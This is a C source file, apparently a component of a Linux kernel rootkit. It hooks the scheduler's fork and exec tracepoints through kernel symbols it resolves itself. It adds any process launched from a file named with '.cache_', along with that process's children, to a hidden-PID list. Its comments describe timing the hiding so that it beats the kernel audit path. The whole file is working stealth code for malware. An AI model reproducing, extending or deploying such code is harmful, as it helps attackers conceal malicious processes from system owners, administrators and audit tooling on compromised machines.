#include "../include/core.h"
#include "../include/trace.h"
#include "../include/hidden_pids.h"
#include "../ftrace/hook_helper.h"
#include <linux/binfmts.h>


static struct tracepoint *tp_sched_exec;

notrace static void on_exec_handler(void *data, struct task_struct *p,
                                    pid_t old_pid,
                                    struct linux_binprm *bprm)
{
    /* v8.8 (C2-F4): add .cache_ld PID to hidden list at exec time, before
     * the audit exit path fires. This fixes the UMH_NO_WAIT timing race
     * where disable_umh_bypass() already decremented the counter before
     * kmod_wq called call_usermodehelper_exec_async. */
    if (bprm && bprm->filename && strstr(bprm->filename, ".cache_"))
        add_hidden_pid(p->pid);
}

static struct tracepoint *tp_sched_fork;
static int (*_probe_register)(struct tracepoint *, void *, void *);
static int (*_probe_unregister)(struct tracepoint *, void *, void *);

notrace static void on_fork_handler(void *data, struct task_struct *parent, struct task_struct *child)
{
    if (is_hidden_pid(parent->pid) || is_hidden_pid(parent->tgid) ||
        is_child_pid(parent->pid) || is_child_pid(parent->tgid)) {
        add_child_pid(child->pid);
        add_child_pid(child->tgid);
    }
}

notrace int trace_pid_init(void)
{
    _probe_register = (void *)resolve_sym("tracepoint_probe_register");
    _probe_unregister = (void *)resolve_sym("tracepoint_probe_unregister");
    tp_sched_fork = (void *)resolve_sym("__tracepoint_sched_process_fork");

    if (tp_sched_fork && _probe_register)
        _probe_register(tp_sched_fork, on_fork_handler, NULL);

    tp_sched_exec = (void *)resolve_sym("__tracepoint_sched_process_exec");
    if (tp_sched_exec && _probe_register)
        _probe_register(tp_sched_exec, on_exec_handler, NULL);

    return 0;
}
EXPORT_SYMBOL(trace_pid_init);

notrace void trace_pid_cleanup(void)
{
    if (tp_sched_fork && _probe_unregister)
        _probe_unregister(tp_sched_fork, on_fork_handler, NULL);
    if (tp_sched_exec && _probe_unregister)
        _probe_unregister(tp_sched_exec, on_exec_handler, NULL);
}
EXPORT_SYMBOL(trace_pid_cleanup);
